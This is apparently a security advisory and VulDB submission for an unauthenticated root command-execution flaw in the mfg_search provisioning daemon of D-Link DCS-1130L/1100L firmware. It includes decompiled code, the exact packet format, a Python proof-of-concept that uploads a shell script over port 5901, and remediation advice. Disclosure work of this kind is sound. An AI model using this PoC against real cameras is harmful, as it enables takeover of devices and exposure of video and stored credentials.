# [CVE-TBD] D-Link DCS-1130L v1.08.8707 Unauthenticated OS Command Execution

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-1130L
- Version or Commit: v1.08.8707
- Vulnerability: Missing Authentication for Critical Function (CWE-306) leading to OS Command Execution
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A missing-authentication vulnerability was discovered in D-Link DCS-1130L and DCS-1100L firmware v1.08.8707. The factory-provisioning daemon /sbin/mfg_search, started unconditionally at boot from /etc/rc.d/rcS.d/S98mfg_search.sh, listens on UDP port 5901 and accepts a plaintext 64-byte command block whose only check is that it begins with the static string "ALPHA-MFG-TEST". Command 2 (CMD_BOOT_MFG) makes the daemon listen on TCP port 5901, read an attacker-supplied file whose length is taken from the same UDP packet, store it as /tmp/mfg_pl1029cam_tmp with mode 0755, and after two grep filters that merely require the file to contain the strings "mfg_pl1029cam" and "sn00py" move it to /tmp/mfg_pl1029cam and execute it with system("/tmp/mfg_pl1029cam &") with root privileges; no credential, session token, signature or challenge is involved, and the two strings can be embedded in any payload. Reproduction: send the UDP command block with command=2 and the payload length, then connect to TCP port 5901 from an address inside the device subnet and send a shell script containing the two marker strings; the device answers "OK" and the script's output appears in files under /tmp, proving execution as uid 0. Command 1 (CMD_SET_IP) additionally reconfigures the device IP address without authentication. Because main() arms alarm(90), the daemon terminates 90 seconds after start, so exploitation has to happen inside the post-boot provisioning window, which is re-opened by any power cycle or reboot. Proposed CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H (7.5).
```

---

## Technical Disclosure

### Summary

D-Link DCS-1130L / DCS-1100L firmware v1.08.8707 ships `/sbin/mfg_search`, an
Alpha Networks factory-provisioning daemon that is started unconditionally on every boot.
It implements an unauthenticated plaintext protocol on UDP port 5901 whose
`CMD_BOOT_MFG` command accepts an arbitrary file over TCP port 5901 and executes it as
root. A single static magic string, plus two `grep` sub-string filters that any payload
can satisfy, are the only gates. An attacker on the LAN who can reach the device during
the post-boot provisioning window obtains root code execution.

### Affected Product and Firmware

| Field | Value |
| --- | --- |
| Vendor | D-Link (device OEM: Alpha Networks) |
| Product | DCS-1130L (Wireless N Network Camera) / DCS-1100L (wired variant, same image) |
| Tested firmware | v1.08.8707 (REVA), release notes dated 2015-05-04 |
| Image file | `DCS-1130L_DCS-1100L_1.08_8707.bin`, 8,026,503 bytes |
| Image SHA-256 | `b472a423b7aa20855fa0b5ebd2508e337fb933c67e43630f3aba196bf5fe1c57` |
| Download SHA-256 | `f3f1f3fc73011ef5352aedad7eeae43cf3ad39845302642d3a2682975a64bf56` (`DCS-1130_REVA_FIRMWARE_1.08.8707.ZIP`) |
| CPU / ABI | ARM (ARMv5TE, EABI, soft-float), Linux, uClibc 0.9.28, lighttpd 1.4.26-devel |
| Filesystem | CramFS root filesystem at offset 0x105987 (6,082,560 bytes) |
| Vulnerable binary | `/sbin/mfg_search`, 19,040 bytes, ELF32 ARM, stripped |
| Binary SHA-256 | `b04198c5f1badf13e9c23396a0dbac34b0c35be1d478bc901e0fe4154e888819` |
| Startup | `/etc/rc.d/rcS.d/S98mfg_search.sh` -> `/etc/rc.d/init.d/mfg_search.sh start` (run at every boot, no condition) |

### Vulnerability Details and Root Cause

`mfg_search` is a manufacturing-time helper. `main()` (virtual address `0xAEF0`,
image base `0x8000`) forks into the background, creates a UDP socket bound to
`0.0.0.0:5901`, joins the multicast group `224.0.0.1`, arms `alarm(90)` and then loops
on `recvfrom(fd, buf, 0x40, ...)`. The received block is interpreted as:

```
offset 0..13  "ALPHA-MFG-TEST"     <- the only "authentication"
offset 16..19 command (u32 LE)     0 = CMD_SEARCH_DUT, 1 = CMD_SET_IP, 2 = CMD_BOOT_MFG
offset 20..23 payload length (u32 LE)
offset 32..   command data
```

`main()` validates the block with `strcmp(buf, "ALPHA-MFG-TEST")` only, then dispatches.
`CMD_BOOT_MFG` calls `boot_mfg()` (`0xA28C`, log strings `boot_mfg() in mfg_search.c at
649`):

```c
/* boot_mfg(), abridged from the decompiled binary */
s = malloc(len + 8);
fd = socket(AF_INET, SOCK_STREAM, 0);
addr.sin_port = htons(5901);            /* sa_data[0]=23, sa_data[1]=13 */
bind(fd, &addr, 16); listen(fd, 1);
c = accept(fd, &peer, &alen);
if ((peer_ip & netmask) != (local_ip & netmask)) return -1;   /* only same-subnet check */
while (remaining) { n = read(c, p, 1024); p += n; remaining -= n; }
sprintf(file, "%s%s", "/tmp/", "mfg_pl1029cam_tmp");
w = open(file, O_RDWR|O_CREAT|O_TRUNC, 0755);
write(w, s, len); close(w);
sprintf(cmd, "grep %s %s", "mfg_pl1029cam", file);  popen(cmd, "r");  /* filter 1 */
sprintf(cmd, "grep %s %s", "sn00py", file);         popen(cmd, "r");  /* filter 2 */
sprintf(cmd, "mv %s%s %s%s", "/tmp/", "mfg_pl1029cam_tmp", "/tmp/", "mfg_pl1029cam");
system(cmd);
strcpy(cmd, "/tmp/mfg_pl1029cam"); strcat(cmd, " &");
system(cmd);                            /* executes the uploaded file as root */
```

The two `grep` invocations are the only content validation. They require the uploaded
file to contain the literal strings `mfg_pl1029cam` and `sn00py`; both can be placed in a
comment or in an `echo`, so any shell script, ELF binary or other executable passes. The
file is created with mode `0755` and executed through `system()`, which runs
`/bin/sh -c "/tmp/mfg_pl1029cam &"` with the daemon's privileges - `init` starts
`mfg_search` as root and no privilege drop occurs.

`CMD_SET_IP` (`1`) is a second, independent misuse of the same unauthenticated channel:
it runs `system("kill -9 \`pidof udhcpc\`")` and then reconfigures `eth0`/`ra0` with the
IP address supplied in the packet (`inet_aton()` + `ioctl(SIOCSIFADDR)`), i.e. an
unauthenticated attacker can move the camera to another address.

### Vulnerable Component / Function / Call Chain

```
/etc/rc.d/rcS.d/S98mfg_search.sh
  -> /etc/rc.d/init.d/mfg_search.sh start            (unconditional at boot)
     -> /sbin/mfg_search
        main()                    @ 0xAEF0  packet dispatch, alarm(90), fork
          sub_9DF4() init_socket  @ 0x9DF4  bind UDP 5901, IP_ADD_MEMBERSHIP 224.0.0.1
          sub_9C08() send_status  @ 0x9C08  "ACK" / "OK" / "ERR" replies
          sub_A28C() boot_mfg     @ 0xA28C  TCP 5901 upload -> /tmp/mfg_pl1029cam -> system()
          handler()               @ 0x8CDC  SIGALRM -> "mfg_search exit (timeout)", exit(0)
```

### Authentication Requirements and Attack Conditions

* No authentication of any kind: the 14-byte string `ALPHA-MFG-TEST` is a protocol
  magic, not a secret (it is a plain `.rodata` constant at `0x3CC0`), and the two
  `grep` markers (`mfg_pl1029cam`, `sn00py`) are also static strings in the same binary.
* Network position: the UDP command block is accepted from any source address, but
  `boot_mfg()` only accepts the TCP data connection if the client address is inside the
  device's own subnet (`(peer & netmask) == (local & netmask)`). A LAN/L2-adjacent
  attacker therefore satisfies the requirement; no credentials and no user interaction
  are needed.
* Timing: `main()` arms `alarm(0x5A)` (90 seconds) once, and `handler()` calls `exit(0)`
  when it fires, so the service is only alive for the first ~90 seconds after it is
  started at boot. The window is re-opened by any reboot or power cycle of the camera.
  No watchdog or respawn entry restarts the daemon.

### Proof of Concept and Reproduction

Emulated device: the extracted CramFS root filesystem of v1.08.8707 with the stock
`/sbin/mfg_search` binary, executed under `qemu-arm` user-mode emulation inside an
isolated network namespace (device `eth0` 10.99.0.2/24, client 10.99.0.1/24), so that
both endpoints are inside the same subnet as `boot_mfg()` requires.

1. Send `CMD_BOOT_MFG` and upload a script (`poc.py` in this directory does both steps):

```python
block = bytearray(64)
block[0:14] = b"ALPHA-MFG-TEST"
struct.pack_into("<I", block, 16, 2)          # CMD_BOOT_MFG
struct.pack_into("<I", block, 20, len(payload))
udp.sendto(bytes(block), (device, 5901))
time.sleep(0.3)
tcp = socket.create_connection((device, 5901))
tcp.sendall(payload)
```

with the payload:

```sh
#!/bin/sh
# mfg_pl1029cam sn00py
id > /tmp/mfg_rce_proof
echo done > /tmp/mfg_boot_finished
```

2. Observed device replies (UDP 5901, one "ACK" datagram and one final status datagram):

```
ALPHA-MFG-TEST ... ACK
ALPHA-MFG-TEST 02 00 00 00 01 00 00 00 ... OK
```

3. Observed result inside the firmware root filesystem:

```
-rwxr-xr-x 1 root root 132 /tmp/mfg_pl1029cam        <- uploaded payload, mode 0755
-rw-r--r-- 1 root root  12 /tmp/mfg_rce_proof
# cat /tmp/mfg_rce_proof
uid=0 gid=0
```

The PoC writes two files under `/tmp`.

### Observed Results and Evidence

| Step | Result |
| --- | --- |
| UDP 5901 command 0 (`CMD_SEARCH_DUT`) | replies `ACK` then status `OK` - service is live |
| UDP 5901 command 2 + TCP 5901 upload of the script | replies `ACK` then status `OK` |
| Files created on the device | `/tmp/mfg_pl1029cam` (0755, 132 bytes), `/tmp/mfg_rce_proof` |
| Content of `/tmp/mfg_rce_proof` | `uid=0 gid=0` - the uploaded code ran as root |
| `/tmp/mfg_boot_finished` | created by the payload; the daemon's wait loop then answered `OK` |
| Service lifetime | answers at t=1 s and t=31 s, process gone at t=91 s; log line `alarm_handler: mfg_search exit (timeout)` |

### Security Impact

An attacker with access to the camera's LAN segment obtains arbitrary command execution
with root privileges, without any credential. Because `mfg_search` runs as root, the
attacker controls the whole device: confidentiality (live video/audio, stored
credentials and Wi-Fi keys in the configuration database), integrity (persistent
modifications, access to the `/opt` mydlink agent, firmware update paths) and
availability. The same unauthenticated channel can also move the device to a different
IP address (`CMD_SET_IP`), which is enough to take a camera off the network.

The exploit must be delivered inside the ~90-second post-boot provisioning window
(re-opened by a power cycle or any reboot). This is a boot-time race, so the attack is
rated with high attack complexity rather than low.

- CWE-306 (Missing Authentication for Critical Function); the resulting primitive is
  arbitrary OS command execution / code execution as root.
- CVSS 3.1: `AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` = 7.5 (High).

### Related CVEs / Novelty Analysis

* **CVE-2017-8413 / CVE-2017-8416** - D-Link DCS-1100/DCS-1130, command execution and
  buffer overflow in the *`/opt/dldps2121`* daemon on **UDP 5978** (D-Link mobile-app
  discovery protocol with `len`, type, `M=`, `D=`, `C=` fields). Different binary,
  different protocol, different ports, different root cause; both CVEs describe code
  that is not present in `mfg_search`.
* **CVE-2017-8404 / 8408 / 8411** - `cgibox` and `libmailutils` command injection via
  SMB/e-mail settings; unrelated component.
* **CVE-2017-8414** - `orthrus` UPnP `sprintf`; **CVE-2017-8410 / 8405** - `rtspd`;
  **CVE-2017-8412** - `mp4ts`; **CVE-2017-8415** - busybox `telnetd`; all unrelated.
* The 2017 Synopsys review that produced the CVE-2017-84xx batch was checked in full:
  it does not mention `mfg_search`, `ALPHA-MFG-TEST` or port 5901.
* NVD keyword search `mfg_search`: 0 results. GitHub code search `mfg_search`: only an
  unrelated firmware-extraction repository containing the same rootfs files, with no
  advisory or analysis.

The unauthenticated upload-and-execute provisioning service has not been described in
any public advisory, exploit database entry or CVE record found during this research.

### Suggested Remediation

* Do not start `mfg_search` on production units. Gate `/etc/rc.d/rcS.d/S98mfg_search.sh`
  on a manufacturing flag stored in the protected PIB/NOR area, and remove the daemon
  from production firmware builds.
* If factory provisioning must stay, require a per-device secret (signed challenge or a
  key derived from the device's PIB) before accepting `CMD_BOOT_MFG`, and verify a
  signature over the uploaded image instead of `grep`-ing for static strings.
* Never place an uploaded file in an executable path and pass it to `system()`; use
  `execve()` with a fixed argv after signature verification.
* Close the UDP socket after the provisioning window instead of relying on `alarm(90)`,
  and bind it to the provisioning interface only.

### Disclosure Status

- [x] Isolated-environment (firmware rehosting) verification complete
- [x] Vendor notification handled by the team before public submission
- [ ] CVE requested via VulDB submission (pending)
